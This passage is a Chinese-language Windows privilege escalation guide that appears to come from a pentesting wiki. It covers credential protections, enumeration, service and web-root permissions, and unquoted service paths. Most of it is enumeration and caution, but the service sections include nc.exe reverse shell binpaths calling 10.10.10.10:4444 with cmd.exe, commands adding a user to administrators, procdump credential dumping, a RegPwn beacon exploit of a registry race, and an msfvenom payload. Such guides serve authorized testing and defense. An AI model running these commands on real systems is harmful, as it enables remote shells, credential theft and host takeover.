**LAPS**旨在**管理本地管理员密码**，确保加入域的计算机上的每个密码都**唯一、随机且定期更新**。这些密码安全地存储在 Active Directory 中，只有通过 ACL 获得足够权限的用户才能访问；如果获得授权，他们便可以查看本地管理员密码。


{{#ref}}
../active-directory-methodology/laps.md
{{#endref}}

### WDigest

如果已启用，**明文密码会存储在 LSASS**（本地安全机构子系统服务）中。\
[**此页面提供有关 WDigest 的更多信息**](../stealing-credentials/credentials-protections.md#wdigest)。

```bash
reg query 'HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest' /v UseLogonCredential
```

### <span class="translation-source-anchor" id="lsa-protection"></span>LSA 保护

从**Windows 8.1**开始，Microsoft 引入了针对本地安全机构 (LSA) 的增强保护，以**阻止**不受信任的进程尝试**读取其内存**或注入代码，从而进一步保护系统。\
[**此处提供有关 LSA 保护的更多信息**](../stealing-credentials/credentials-protections.md#lsa-protection)。

```bash
reg query 'HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\LSA' /v RunAsPPL
```

### <span class="translation-source-anchor" id="credentials-guard"></span>凭据保护

**凭据保护程序**在 **Windows 10** 中首次推出。它旨在保护设备上存储的凭据，防范哈希传递攻击等威胁。[**点击此处了解有关凭据保护程序的更多信息。**](../stealing-credentials/credentials-protections.md#credential-guard)

```bash
reg query 'HKLM\System\CurrentControlSet\Control\LSA' /v LsaCfgFlags
```

### <span class="translation-source-anchor" id="cached-credentials"></span>缓存的凭据

**域凭据**由**本地安全机构** (LSA) 验证，并由操作系统组件使用。当用户的登录数据通过已注册的安全包验证后，通常会为该用户建立域凭据。\
[**点击此处了解有关缓存凭据的更多信息**](../stealing-credentials/credentials-protections.md#cached-credentials)。

```bash
reg query "HKEY_LOCAL_MACHINE\SOFTWARE\MICROSOFT\WINDOWS NT\CURRENTVERSION\WINLOGON" /v CACHEDLOGONSCOUNT
```

## <span class="translation-source-anchor" id="users--groups"></span>用户和群组

### <span class="translation-source-anchor" id="enumerate-users--groups"></span>枚举用户和组

请检查你所属的组是否拥有值得关注的权限

```bash
# CMD
net users %username% #Me
net users #All local users
net localgroup #Groups
net localgroup Administrators #Who is inside Administrators group
whoami /all #Check the privileges

# PS
Get-WmiObject -Class Win32_UserAccount
Get-LocalUser | ft Name,Enabled,LastLogon
Get-ChildItem C:\Users -Force | select Name
Get-LocalGroupMember Administrators | ft Name, PrincipalSource
```

### <span class="translation-source-anchor" id="privileged-groups"></span>特权组

如果你**属于某个特权组，可能就能提升权限**。在此了解特权组，以及如何滥用它们来提升权限：


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### <span class="translation-source-anchor" id="token-manipulation"></span>令牌操纵

在此页面**了解更多**关于 **令牌** 的信息：[**Windows 令牌**](../authentication-credentials-uac-and-efs/index.html#access-tokens)。\
查看以下页面，**了解值得关注的令牌**以及如何滥用它们：


{{#ref}}
privilege-escalation-abusing-tokens.md
{{#endref}}

### <span class="translation-source-anchor" id="logged-users--sessions"></span>已登录用户 / 会话

```bash
qwinsta
klist sessions
```

### <span class="translation-source-anchor" id="home-folders"></span>主文件夹

```bash
dir C:\Users
Get-ChildItem C:\Users
```

### <span class="translation-source-anchor" id="password-policy"></span>密码策略

```bash
net accounts
```

### <span class="translation-source-anchor" id="get-the-content-of-the-clipboard"></span>获取剪贴板内容

```bash
powershell -command "Get-Clipboard"
```

## <span class="translation-source-anchor" id="running-processes"></span>正在运行的进程

### <span class="translation-source-anchor" id="file-and-folder-permissions"></span>文件和文件夹权限

首先，列出进程，**检查进程命令行中是否包含密码**。\
检查你是否能**覆盖正在运行的某个二进制文件**，或者是否对该二进制文件所在的文件夹具有写入权限，以利用潜在的 [**DLL 劫持攻击**](dll-hijacking/index.html)：

```bash
Tasklist /SVC #List processes running and services
tasklist /v /fi "username eq system" #Filter "system" processes

#With allowed Usernames
Get-WmiObject -Query "Select * from Win32_Process" | where {$_.Name -notlike "svchost*"} | Select Name, Handle, @{Label="Owner";Expression={$_.GetOwner().User}} | ft -AutoSize

#Without usernames
Get-Process | where {$_.ProcessName -notlike "svchost*"} | ft ProcessName, Id
```

务必检查是否有 [**electron/cef/chromium 调试器**正在运行；你可以滥用它来提升权限](../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md)。

调试器侦听程序可能只会短暂运行，因此在某次被动端口快照中未发现它，并不能证明它从未暴露过。将观察到的任何侦听程序与其 PID、进程所有者，以及低权限用户能否访问它进行关联；仅凭应用名称或调试标志，无法证明存在跨用户代码执行。保持例行枚举为被动操作，而不是发送调试器命令。

**检查进程二进制文件的权限**

```bash
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v "system32"^|find ":"') do (
	for /f eol^=^"^ delims^=^" %%z in ('echo %%x') do (
		icacls "%%z"
2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo.
	)
)
```

**检查进程二进制文件所在文件夹的权限（**[**DLL 劫持**](dll-hijacking/index.html)）

```bash
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v
"system32"^|find ":"') do for /f eol^=^"^ delims^=^" %%y in ('echo %%x') do (
	icacls "%%~dpy\" 2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users
todos %username%" && echo.
)
```

### <span class="translation-source-anchor" id="snort-dynamic-preprocessor-directories"></span>Snort 动态预处理器目录

Snort 2 可以从配置中声明的 `dynamicpreprocessor directory` 加载共享库；该配置由 `snort.exe -c <config>` 选择。对于以不同账户运行 Snort 的计划任务或服务，请检查该任务或服务实际使用的配置以及其中声明的模块目录 ACL。如果你的令牌可以在该目录中创建文件，那么当该任务或服务下次加载模块时，此路径就值得作为代码执行风险进行审查。验证运行账户的有效权限、当前配置、模块兼容性，以及任何拒绝访问或共享限制；仅凭目录可写并不能证明存在权限提升。[Snort 的动态预处理器文档](https://www.snort.org/documents/dpx-readme)介绍了运行时模块加载。

### <span class="translation-source-anchor" id="privileged-web-service-with-a-writable-document-root"></span>具有可写文档根目录的特权 Web 服务

在 Windows Apache 安装中，将服务的可执行文件路径和运行账户与其生效的 `DocumentRoot` 及 `httpd.conf` 进行比对。对于常见的 XAMPP 布局，请检查 `C:\xampp\apache\conf\httpd.conf` 以及其中配置的文档根目录 ACL，该目录通常是 `C:\xampp\htdocs`。如果权限较低的用户能够在该根目录中创建文件，而 Apache 以 `LocalSystem` 身份运行，则服务器端代码执行可能跨越主机权限边界。确认服务正在运行、实际提供服务的路径准确无误，并且服务器端处理程序会处理该文件类型；仅仅根目录可写只能证明可以创建文件。检查 ACL 时不要写入测试文件：

```powershell
Get-CimInstance Win32_Service -Filter "Name='Apache2.4'" | Select-Object Name, State, StartName, PathName
Select-String -Path 'C:\xampp\apache\conf\httpd.conf' -Pattern '^\s*DocumentRoot\s+'
icacls 'C:\xampp\htdocs'
```

对于常见的 WAMP 安装，服务可能指向带版本号的 `C:\wamp64\bin\apache\apache*\bin\httpd.exe`（32 位布局中则可能是 `C:\wamp\...`），其配置文件位于旁边的 `conf\httpd.conf`，默认根目录则为 `C:\wamp64\www` 或 `C:\wamp\www`。请一并检查准确的服务映像、其运行身份、实际生效的 `DocumentRoot`（包括 `${INSTALL_DIR}` 的展开和虚拟主机覆盖设置），以及根目录 ACL。WAMP 目录可写并不能证明 Apache 以 `SYSTEM` 身份运行或会执行提交的文件。[Apache 文档介绍了 Windows 服务如何选择配置](https://httpd.apache.org/docs/2.4/platform/windows.html#winnt-service)。

### <span class="translation-source-anchor" id="writable-iis-root-and-application-pool-network-identity"></span>可写的 IIS 根目录和应用程序池网络身份

对于 IIS，请将可写的物理目录对应到 `applicationHost.config` 中的**活动站点/应用程序**，然后确定其配置的应用程序池和服务器端处理程序。只有在 IIS 会处理该文件类型且路由可访问的情况下，放置在所提供目录中的代码才会以应用程序池身份运行。在将可写目录视为代码执行风险之前，请检查当前用户有效的文件创建权限、站点运行状态、处理程序以及路径级覆盖设置。

ASP.NET 动态编译还带来了另一条需要审查的路径：应用程序编译目录下生成的文件。默认情况下，相关 .NET Framework 安装目录下会有一个 `Temporary ASP.NET Files` 目录，但应用程序的 `<compilation tempDirectory>` 可以更改该目录。[Microsoft 介绍了该位置及每个应用程序各自的子目录](https://learn.microsoft.com/en-us/previous-versions/aspnet/ms366723%28v%3Dvs.100%29)，并且 [建议在应用程序池之间互不信任时隔离编译目录](https://learn.microsoft.com/en-us/iis/manage/creating-websites/provisioning-iis-7-sites-for-shared-hosting#configuring-aspnet-temporary-compilation-directories)。如果权限较低的令牌能够修改**特定**应用程序缓存中的生成源代码， 请确定该应用程序是否会以权限更高的[工作进程身份](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities)重新编译这些代码。仅凭文件或目录 ACL 并不能证明代码执行：应结合缓存、活动应用程序、有效令牌和 ACL、编译设置、进程身份以及任何重新编译的时间进行判断。仅审查只读元数据；枚举期间不要触发编译或修改缓存文件。

配置为`ApplicationPoolIdentity`或`NetworkService`的 IIS 池，通常会以**主机计算机帐户**身份向域资源进行身份验证，即使其本地令牌的权限可能较低。`LocalSystem`在本地已拥有很高的权限，也会在网络上使用计算机帐户；`LocalService`通常会提供匿名网络凭据。`SpecificUser`池则使用其配置的帐户。[Microsoft 对这些身份类型有相关说明](https://learn.microsoft.com/en-us/iis/configuration/system.applicationhost/applicationpools/add/processmodel)，并且 还说明了[应用程序池的网络身份](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities)。省略的身份设置可能会继承池默认值，而这些默认值会因 IIS 版本而异，因此应确定实际生效的配置，而不是根据池名称猜测。如果代码执行到达具有计算机帐户网络身份的池，请评估**该特定计算机**的目录权限。[DCSync](../active-directory-methodology/dcsync.md)要求在域命名上下文中具有复制权限；仅有机器帐户票证或主机角色，并不能证明具有这些权限。被动枚举应检查配置和 ACL，不要上传文件、发起网络身份验证或请求票证。

对于会启动辅助进程的可读 ASP.NET 处理程序，应追踪任何源自请求的值在身份验证、解密、验证和命令构造过程中的流转。如果处理程序将解码后的令牌拼接到`ProcessStartInfo("cmd", "/c ...")`中，shell 元字符可能会改变命令；[Microsoft 说明了`cmd`的特殊字符](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cmd)。应确认不可信调用方确实能够影响解码后的值并访问该处理程序，然后确定实际生效的应用程序池身份或模拟身份，以及子进程的身份。仅凭可读的源代码行、本地主机侦听器或令牌格式缺陷，并不能证明可以执行特权命令。审查源代码和池配置；被动枚举期间不要发送伪造请求或运行辅助程序。

对于 Windows 上的 PHP 服务，传入[`include` 或 `require`](https://www.php.net/manual/en/function.include.php)的、由请求控制的路径，可能会以工作进程的身份执行低权限用户可写入的 PHP 文件。请确认请求能够到达该语句，解析后的路径指向低权限用户可修改且工作进程可读取的文件，适用的 PHP 路径限制允许执行 include，并且工作进程实际以更高权限运行。仅有环回侦听器或可写文件并不能证明这条攻击链成立；被动枚举期间应检查源代码、服务身份和文件 ACL，不要调用该端点。

### <span class="translation-source-anchor" id="memory-password-mining"></span>内存密码挖掘

可以使用 Sysinternals 的**procdump**创建运行中进程的内存转储。FTP 等服务会将**凭据以明文形式保存在内存中**，尝试转储内存并读取凭据。

```bash
procdump.exe -accepteula -ma <proc_name_tasklist>
```

### <span class="translation-source-anchor" id="insecure-gui-apps"></span>不安全的 GUI 应用

**以 SYSTEM 身份运行的应用程序可能允许用户启动 CMD 或浏览目录。**

示例：“Windows 帮助和支持”（Windows + F1），搜索“命令提示符”，点击“单击以打开命令提示符”

### <span class="translation-source-anchor" id="privileged-project-file-import"></span>以高权限导入项目文件

自动从低权限用户可写的投放目录打开项目的应用程序，会在导入程序账户的权限下跨越输入信任边界。检查**确切的可写路径**、打开该路径的进程或任务、其有效身份以及解析器构建版本。[Ghidra 项目打开/恢复的历史问题](https://github.com/NationalSecurityAgency/ghidra/issues/71)允许在项目元数据中使用 XML 外部实体；如果[出站 SMB 和 NTLM 策略](https://learn.microsoft.com/en-us/windows-server/storage/file-server/smb-ntlm-blocking)允许，Windows 上的网络实体可能导致以导入账户的身份进行身份验证。这是凭据暴露的线索，并不意味着可以立即获得管理员权限：响应还必须能通过另一个已授权或存在漏洞的路径使用，并且必须根据当前构建版本的实际补丁状态进行评估。被动枚举期间不要打开特制项目；应检查导入工作流和 ACL。

## <span class="translation-source-anchor" id="services"></span>服务

服务控制管理器（SCM）对象的[`SC_MANAGER_CREATE_SERVICE`权限](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights)，与现有服务上的权限彼此独立。针对该权限成功发出的只读[`OpenSCManager`访问请求](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-openscmanagerw)，只是值得进一步审查的线索，并不能证明可以运行新服务。[`CreateService`会返回一个句柄](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicew)，其服务访问权限是在创建时请求的；之后重新打开该服务时会进行单独的访问检查，即使可以使用原始句柄，也可能会失败。应分别验证有效的本地或远程令牌、授予的句柄权限、服务账户、启动策略和可执行文件路径。被动枚举期间不要创建或启动服务。

对于远程服务安装路径，应将这些 SCM 权限与目标上的共享目录相关联，并确认**同一网络登录会话**能够写入该目录、其底层 NTFS ACL，以及服务账户能够运行的本地可执行文件路径。如果同时存在异常宽泛的 SCM 权限和文件放置路径，非管理员账户也可能跨越此边界；并非必然需要管理共享。仅有共享目录写入权限，或仅有 SCM 创建服务的线索，都不能证明新服务可以以更高权限的身份启动。

现有服务可能会在启动、关闭或其他生命周期事件中调用辅助可执行文件，即使该辅助文件未出现在其`ImagePath`中。如果辅助程序名称解析到低权限用户可写的目录，而服务以更高权限运行，那么缺失的辅助文件可能是有条件的替换目标。确认**实际服务代码或有文档记录的辅助程序调用**、解析后的可执行文件路径和搜索顺序、目录创建权限、服务身份以及可用的生命周期触发条件。服务目录可写或文件缺失本身，并不能证明服务会加载该文件；被动审查不应启动或停止服务。

对于现有服务，[`SERVICE_START`允许向`StartService`提供参数](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-startservicew)；它与[`SERVICE_CHANGE_CONFIG`](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights)不同。在将启动权限视为不只是控制权限之前，请先查看服务代码或有文档记录的接口。如果它会将调用者选择的参数用作日志或导出路径，请核实服务身份、参数到写入操作的确切流程、路径限制以及**所创建文件**的权限。只有在另有特权使用者或加载程序会接受该文件时，写入受保护目录才可能导致权限提升；仅有可写日志或启动权限并不足够。被动盘点不应启动服务或创建测试文件。

对于 NSClient++ 监控代理，可读取的`nsclient.ini`是一个**配置审查线索**：其中可能包含 Web 凭据，而`boot.ini`可能会将配置重定向到其他位置。请检查实际服务帐户、WEB 侦听器及访问策略，并确认经过身份验证的角色是否能够更改设置或脚本。要实现特权执行，还需要启用`CheckExternalScripts`（或其他执行路径）、拥有注册或修改命令的有效权限，以及一个能以服务身份运行该命令的触发机制。仅侦听环回地址的侦听器仍可能被本地用户访问，但文件路径、密码或侦听器本身都不能证明存在这些权限。请在不显示机密或被动枚举期间调用 Web API 的情况下，检查元数据和权限。请参阅[NSClient++ 文件布局](https://nsclient.org/docs/concepts/file-layout/)、[Web 和脚本安全指南](https://nsclient.org/docs/setup/securing/)以及[外部脚本配置](https://nsclient.org/docs/reference/check/CheckExternalScripts/)。

如果服务的`ImagePath`为`nssm.exe`，请检查服务实际的运行帐户及其`HKLM\SYSTEM\CurrentControlSet\Services\<name>\Parameters\Application`值：[NSSM 会将子应用程序存储在此处](https://git.nssm.cc/nssm/nssm/src/96e7f4484a3dc962482c240909fd52b0e0226a60/registry.h)，而`AppDirectory`是其配置的工作目录。在将包装程序的权限视为服务边界的全部依据之前，请检查子可执行文件及其父目录的 ACL。该子进程公开的本地 WCF 或 SOAP 端点是另一个审查线索：请确认低权限用户能够访问该侦听器、该操作确实接受其输入，以及服务子进程会以更高权限身份执行不安全操作。服务帐户、端点 URL 或可写路径本身都不能证明存在权限提升；被动枚举期间请勿调用服务操作。

对于自定义 WCF 操作，请追踪调用者可控字符串是否会进入任何 PowerShell runspace。[`Pipeline.Commands.AddScript`会添加脚本文本](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.commandcollection.addscript)， 而[`Pipeline.Invoke`会运行管道](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.pipeline.invoke)。带有 Windows 传输凭据的[`netTcpBinding`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/wcf/transport-of-nettcpbinding)会对客户端进行身份验证， 但必须另行检查调用该**特定**操作的授权，以及 runspace 的有效身份。如果低权限调用者的输入会流入高权限服务身份下的`AddScript`，这就构成代码执行边界；仅有侦听端口、经过身份验证的客户端，或无关程序集中的未使用方法，都不足以证明这一点。请静态检查已部署服务、契约、授权和模拟设置，枚举期间不要调用端点。

服务触发器会让 Windows 在特定条件发生时启动服务（例如命名管道/RPC 端点活动、ETW 事件、IP 可用、设备接入、GPO 刷新等）。即使没有 SERVICE_START 权限，通常也可以通过触发其触发器来启动特权服务。此处提供枚举和激活技术：

-
{{#ref}}
service-triggers.md
{{#endref}}

### <span class="translation-source-anchor" id="visual-studio-diagnostic-collector-service"></span>Visual Studio 诊断收集器服务

安装了 C/C++ 工具的 Visual Studio 可能包含 `VSStandardCollectorService150`，这是一项配置为以 `LocalSystem` 身份运行的诊断服务。[CVE-2024-20656](https://www.mdsec.co.uk/2024/01/cve-2024-20656-local-privilege-escalation-in-vsstandardcollectorservice150-service/) 利用 junction 和对象管理器链接竞争条件，重定向了服务 DACL 重置操作。已演示的提权还需要可用的 Visual Studio Setup WMI Provider MSI 修复路径及其 `C:\ProgramData\Microsoft\VisualStudio\SetupWMI\MofCompiler.exe` 目标组件。该组件已于 2024 年 1 月修复。

进行被动排查时，请检查该服务的帐户和二进制文件路径，确认 Setup WMI 编译器路径是否存在，并核实已安装组件的修补状态。仅凭服务条目、Visual Studio 产品版本或编译器文件，无法确定主机是否存在漏洞。检查时无需启动服务或运行修复操作。

获取服务列表：

```bash
net start
wmic service list brief
sc query
Get-Service
```

### <span class="translation-source-anchor" id="permissions"></span>权限

可以使用 **sc** 获取服务信息

```bash
sc qc <service_name>
```

建议使用 _Sysinternals_ 提供的 **accesschk** 二进制文件，检查每项服务所需的权限级别。

```bash
accesschk.exe -ucqv <Service_Name> #Check rights for different groups
```

建议检查“Authenticated Users”是否可以修改任何服务：

```bash
accesschk.exe -uwcqv "Authenticated Users" * /accepteula
accesschk.exe -uwcqv %USERNAME% * /accepteula
accesschk.exe -uwcqv "BUILTIN\Users" * /accepteula 2>nul
accesschk.exe -uwcqv "Todos" * /accepteula ::Spanish version
```

[可在此处下载适用于 XP 的 accesschk.exe](https://github.com/ankh2054/windows-pentest/raw/master/Privelege/accesschk-2003-xp.exe)

### <span class="translation-source-anchor" id="enable-service"></span>启用服务

如果遇到此错误（例如在 SSDPSRV 上）：

_系统错误 1058。_\
_无法启动服务，原因可能是该服务已被禁用，或者没有与之关联的已启用设备。_

可以使用以下命令启用它

```bash
sc config SSDPSRV start= demand
sc config SSDPSRV obj= ".\LocalSystem" password= ""
```

**请注意，服务 upnphost 依赖 SSDPSRV 才能工作（适用于 XP SP1）**

解决此问题的**另一种方法**是运行：

```
sc.exe config usosvc start= auto
```

### <span class="translation-source-anchor" id="modify-service-binary-path"></span>**修改服务二进制文件路径**

如果“Authenticated users”组对某项服务拥有 **SERVICE_ALL_ACCESS** 权限，就可以修改该服务的可执行二进制文件。使用 **sc** 进行修改并执行：

```bash
sc config <Service_Name> binpath= "C:\nc.exe -nv 127.0.0.1 9988 -e C:\WINDOWS\System32\cmd.exe"
sc config <Service_Name> binpath= "net localgroup administrators username /add"
sc config <Service_Name> binpath= "cmd \c C:\Users\nc.exe 10.10.10.10 4444 -e cmd.exe"

sc config SSDPSRV binpath= "C:\Documents and Settings\PEPE\meter443.exe"
```

### <span class="translation-source-anchor" id="restart-service"></span>重启服务

```bash
wmic service NAMEOFSERVICE call startservice
net stop [service name] && net start [service name]
```

可以通过各种权限提升特权：

- **SERVICE_CHANGE_CONFIG**：允许重新配置服务二进制文件。
- **WRITE_DAC**：允许重新配置权限，从而能够更改服务配置。
- **WRITE_OWNER**：允许获取所有权并重新配置权限。
- **GENERIC_WRITE**：继承更改服务配置的能力。
- **GENERIC_ALL**：同样继承更改服务配置的能力。

可使用 _exploit/windows/local/service_permissions_ 检测并利用此漏洞。

### <span class="translation-source-anchor" id="services-binaries-weak-permissions"></span>服务二进制文件权限配置薄弱

如果服务以 **`LocalSystem`**、**`LocalService`**、**`NetworkService`** 或特权域账户身份运行，但**低权限用户可以修改服务 EXE 文件或其父文件夹**， 通常可以通过**替换二进制文件并重启服务**劫持该服务。

**检查你是否可以修改服务执行的二进制文件**，或者你是否对二进制文件所在的文件夹拥有**写入权限**（[**DLL 劫持**](dll-hijacking/index.html)）。\
你可以使用 **wmic**（不在 system32 中）获取服务执行的所有二进制文件，并使用 **icacls** 检查权限：

```bash
for /f "tokens=2 delims='='" %a in ('wmic service list full^|find /i "pathname"^|find /i /v "system32"') do @echo %a >> %temp%\perm.txt

for /f eol^=^"^ delims^=^" %a in (%temp%\perm.txt) do cmd.exe /c icacls "%a" 2>nul | findstr "(M) (F) :\"
```

你也可以使用 **sc** 和 **icacls**：

```bash
sc qc <service_name>
icacls "C:\path\to\service.exe"

sc query state= all | findstr "SERVICE_NAME:" >> C:\Temp\Servicenames.txt
FOR /F "tokens=2 delims= " %i in (C:\Temp\Servicenames.txt) DO @echo %i >> C:\Temp\services.txt
FOR /F %i in (C:\Temp\services.txt) DO @sc qc %i | findstr "BINARY_PATH_NAME" >> C:\Temp\path.txt
```

查找授予 **`Everyone`**、**`BUILTIN\Users`** 或 **`Authenticated Users`** 的危险 ACL，尤其是服务可执行文件或其所在目录上的 **`(F)`**、**`(M)`**、或 **`(W)`** 权限。一种实用的滥用流程：<sup>[[27]](#references)</sup>

1. 使用 `sc qc <service_name>` 确认服务账户和可执行文件路径。
2. 使用 `icacls <path>` 确认二进制文件可写。
3. 将服务二进制文件替换为有效载荷或有效的恶意服务二进制文件。
4. 使用 `sc stop <service_name> && sc start <service_name>` 重启服务（或等待重启／服务触发）。

有用的自动化检查：<sup>[[28]](#references)</sup>

```powershell
. .\PowerUp.ps1
Get-ModifiableServiceFile -Verbose

SharpUp.exe audit ModifiableServiceBinaries
. .\PrivescCheck.ps1
Invoke-PrivescCheck -Extended -Audit
```

> 如果服务不允许普通用户重启，请检查它是否会在启动时自动运行、是否配置了会重新启动服务的故障操作，或者能否由使用该服务的应用间接触发。

可写的服务 EXE 仍可能被其正在运行的进程锁定。如果 **.NET Framework 服务**有一个可写的相邻 `<service>.exe.config`，格式错误的配置可能导致 CLR 在下一次重启时失败，从而在 `Main()` 运行前释放 EXE。进程退出后，二进制文件即可被替换；但执行仍取决于之后是否启动服务。这是 [AppDomainManager 配置劫持](dll-hijacking/index.html)的一种替代方式，后者利用可写配置，而不替换 EXE。替换二进制文件还需要对 EXE 具有写入权限，并且托管替代文件需要有效配置才能启动。<sup>[[45]](#references)</sup>

### <span class="translation-source-anchor" id="services-registry-modify-permissions"></span>服务注册表修改权限

你应检查是否可以修改任何服务注册表项。\
你可以通过以下操作**检查**对服务**注册表项**的**权限**：

```bash
reg query hklm\System\CurrentControlSet\Services /s /v imagepath #Get the binary paths of the services

#Try to write every service with its current content (to check if you have write permissions)
for /f %a in ('reg query hklm\system\currentcontrolset\services') do del %temp%\reg.hiv 2>nul & reg save %a %temp%\reg.hiv 2>nul && reg restore %a %temp%\reg.hiv 2>nul && echo You can modify %a

get-acl HKLM:\System\CurrentControlSet\services\* | Format-List * | findstr /i "<Username> Users Path Everyone"
```

原始权限测试描述如下：

应检查 **Authenticated Users** 或 **NT AUTHORITY\INTERACTIVE** 是否具有 `FullControl` 权限。如果有，则可以修改服务执行的二进制文件。

检查特定服务项上，**Authenticated Users** 或 **NT AUTHORITY\INTERACTIVE** 是否具有可写入的注册表权限。仅有 ACL 条目并不能证明实际访问权限：拒绝条目、当前令牌和继承的权限都会产生影响。注册表项权限与服务对象的 `SERVICE_CHANGE_CONFIG` 和 `SERVICE_START` 权限彼此独立。要实现权限提升，还需要存在可用的服务配置字段、触发服务的方式，以及权限更高的服务身份。请参阅 Microsoft 的[注册表项权限](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-key-security-and-access-rights)和[服务访问权限参考](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights)。

更改所执行二进制文件的路径：

```bash
reg add HKLM\SYSTEM\CurrentControlSet\services\<service_name> /v ImagePath /t REG_EXPAND_SZ /d C:\path\new\binary /f
```

### <span class="translation-source-anchor" id="registry-symlink-race-to-arbitrary-hklm-value-write-atconfig"></span>注册表符号链接竞争条件导致任意 HKLM 值写入（ATConfig）

某些 Windows 辅助功能会创建每用户的 **ATConfig** 项，之后由 **SYSTEM** 进程将其复制到 HKLM 会话项中。注册表**符号链接竞争条件**可将此特权写入重定向到**任意 HKLM 路径**，从而获得任意 HKLM**值写入**能力。<sup>[[18]](#references)</sup>

项位置（示例：屏幕键盘 `osk`）：

- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATs` 列出已安装的辅助功能。
- `HKCU\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATConfig\<feature>` 存储用户可控的配置。
- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\Session<session id>\ATConfig\<feature>` 在登录/安全桌面切换期间创建，并且用户可写入。

利用流程（CVE-2026-24291 / ATConfig）：

1. 填入要由 SYSTEM 写入的 **HKCU ATConfig** 值。
2. 触发安全桌面复制（例如 **LockWorkstation**），这会启动 AT 代理流程。
3. 通过在 `C:\Program Files\Common Files\microsoft shared\ink\fsdefinitions\oskmenu.xml` 上设置 **oplock** 来**赢得竞争**；oplock 触发时，将 **HKLM Session ATConfig** 项替换为指向受保护 HKLM 目标的**注册表链接**。
4. SYSTEM 会将攻击者选择的值写入重定向后的 HKLM 路径。

获得任意 HKLM 值写入能力后，可通过覆盖服务配置值转向 LPE：

- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\ImagePath`（EXE/命令行）
- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\Parameters\ServiceDll`（DLL）

选择一个普通用户可以启动的服务（例如 **`msiserver`**），并在写入后触发该服务。**注意：** 公开的漏洞利用实现会在竞争过程中**锁定工作站**。

示例工具（RegPwn BOF / 独立版）：<sup>[[19]](#references)</sup>

```bash
beacon> regpwn C:\payload.exe SYSTEM\CurrentControlSet\Services\msiserver ImagePath
beacon> regpwn C:\evil.dll SYSTEM\CurrentControlSet\Services\SomeService\Parameters ServiceDll
net start msiserver
```

### <span class="translation-source-anchor" id="services-registry-appenddataaddsubdirectory-permissions"></span>服务注册表 AppendData/AddSubdirectory 权限

如果你对某个注册表项拥有此权限，这意味着**你可以从该项创建子注册表项**。对于 Windows 服务，这**足以执行任意代码：**


{{#ref}}
appenddata-addsubdirectory-permission-over-service-registry.md
{{#endref}}

### <span class="translation-source-anchor" id="unquoted-service-paths"></span>未加引号的服务路径

如果可执行文件的路径没有用引号括起来，Windows 会尝试执行每个空格前的路径部分。

例如，对于路径 `C:\Program Files\Some Folder\Service.exe`，Windows 会尝试执行：

```bash
C:\Program.exe
C:\Program Files\Some.exe
C:\Program Files\Some Folder\Service.exe
```

列出所有未加引号的服务路径，排除属于 Windows 内置服务的路径：

```bash
wmic service get name,pathname,displayname,startmode | findstr /i auto | findstr /i /v "C:\Windows" | findstr /i /v '\"'
wmic service get name,displayname,pathname,startmode | findstr /i /v "C:\Windows\system32" | findstr /i /v '\"'  # Not only auto services

# Using PowerUp.ps1
Get-ServiceUnquoted -Verbose
```

```bash
for /f "tokens=2" %%n in ('sc query state^= all^| findstr SERVICE_NAME') do (
	for /f "delims=: tokens=1*" %%r in ('sc qc "%%~n" ^| findstr BINARY_PATH_NAME ^| findstr /i /v /l /c:"c:\windows\system32" ^| findstr /v /c:"\""') do (
		echo %%~s | findstr /r /c:"[a-Z][ ][a-Z]" >nul 2>&1 && (echo %%n && echo %%~s && icacls %%s | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%") && echo.
	)
)
```

```bash
gwmi -class Win32_Service -Property Name, DisplayName, PathName, StartMode | Where {$_.StartMode -eq "Auto" -and $_.PathName -notlike "C:\Windows*" -and $_.PathName -notlike '"*'} | select PathName,DisplayName,Name
```

你可以使用 metasploit **检测并利用**此漏洞：`exploit/windows/local/trusted\_service\_path` 你也可以使用 metasploit 手动创建服务二进制文件：

```bash
msfvenom -p windows/exec CMD="net localgroup administrators username /add" -f exe-service -o service.exe
```

### <span class="translation-source-anchor" id="recovery-actions"></span>恢复操作

Windows 允许用户指定服务发生故障时要执行的操作。此功能可以配置为指向一个二进制文件。如果该二进制文件可以被替换，则可能实现权限提升。更多详情请参阅[官方文档](<https://docs.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2008-R2-and-2008/cc753662(v=ws.11)?redirectedfrom=MSDN>)。

## <span class="translation-source-anchor" id="scheduled-task-script-targets"></span>计划任务脚本目标

